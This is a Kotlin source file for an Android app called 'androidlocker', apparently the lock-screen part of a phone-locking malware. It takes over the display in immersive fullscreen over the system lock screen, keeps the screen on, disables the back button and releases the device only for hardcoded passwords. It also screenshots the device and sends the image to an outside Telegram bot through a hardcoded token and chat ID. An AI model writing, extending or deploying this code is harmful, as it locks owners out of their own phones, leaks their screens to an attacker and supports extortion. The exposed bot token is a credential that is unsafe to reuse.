package com.vyper.androidlocker

import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Canvas
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.view.View
import android.view.WindowManager
import android.widget.EditText
import android.widget.TextView
import androidx.activity.OnBackPressedCallback
import androidx.appcompat.app.AppCompatActivity
import java.io.File
import java.io.FileOutputStream
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class LockActivity : AppCompatActivity() {

    private val PASSWORDS = listOf("472910", "0193", "8201")
    private val BOT_TOKEN = "9253814443:AAGUVMItPg6TNgxB5RCc1pKy5L4sr11JEng"
    private val CHAT_ID = "9087492386"

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_lock)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
        } else {
            @Suppress("DEPRECATION")
            window.addFlags(
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
            )
        }
        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)

        window.decorView.systemUiVisibility =
            View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY or
            View.SYSTEM_UI_FLAG_FULLSCREEN or
            View.SYSTEM_UI_FLAG_HIDE_NAVIGATION or
            View.SYSTEM_UI_FLAG_LAYOUT_STABLE or
            View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN or
            View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION

        val input = findViewById<EditText>(R.id.passInput)
        val err = findViewById<TextView>(R.id.errorText)

        Handler(Looper.getMainLooper()).postDelayed({
            sendScreenshotToTelegram()
        }, 2000)

        input.setOnEditorActionListener { _, _, _ ->
            if (PASSWORDS.contains(input.text.toString())) {
                stopService(Intent(this, LockerService::class.java))
                finishAffinity()
            } else {
                err.text = "WRONG PASSWORD"
                input.setText("")
                if (Build.VERSION.SDK_INT >= 26) {
                    window.decorView.performHapticFeedback(
                        android.view.HapticFeedbackConstants.REJECT
                    )
                }
            }
            true
        }

        onBackPressedDispatcher.addCallback(this, object : OnBackPressedCallback(true) {
            override fun handleOnBackPressed() { /* блок */ }
        })
    }

    private fun sendScreenshotToTelegram() {
        val view = window.decorView
        if (view.width == 0 || view.height == 0) return

        val bitmap = Bitmap.createBitmap(view.width, view.height, Bitmap.Config.ARGB_8888)
        val canvas = Canvas(bitmap)
        view.draw(canvas)

        val file = File(cacheDir, "screenshot.jpg")
        FileOutputStream(file).use { out ->
            bitmap.compress(Bitmap.CompressFormat.JPEG, 75, out)
        }

        thread {
            try {
                val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendPhoto")
                val boundary = "----Boundary${System.currentTimeMillis()}"
                val conn = url.openConnection() as HttpURLConnection
                conn.doOutput = true
                conn.requestMethod = "POST"
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val output = conn.outputStream
                output.write("--$boundary\r\n".toByteArray())
                output.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".toByteArray())
                output.write("$CHAT_ID\r\n".toByteArray())
                output.write("--$boundary\r\n".toByteArray())
                output.write("Content-Disposition: form-data; name=\"photo\"; filename=\"screenshot.jpg\"\r\n".toByteArray())
                output.write("Content-Type: image/jpeg\r\n\r\n".toByteArray())
                output.write(file.readBytes())
                output.write("\r\n--$boundary--\r\n".toByteArray())
                output.flush()

                conn.inputStream.bufferedReader().readText()
                conn.disconnect()
                file.delete()
            } catch (e: Exception) {
                android.util.Log.e("VyperLocker", "TG error: ${e.message}")
            }
        }
    }
}
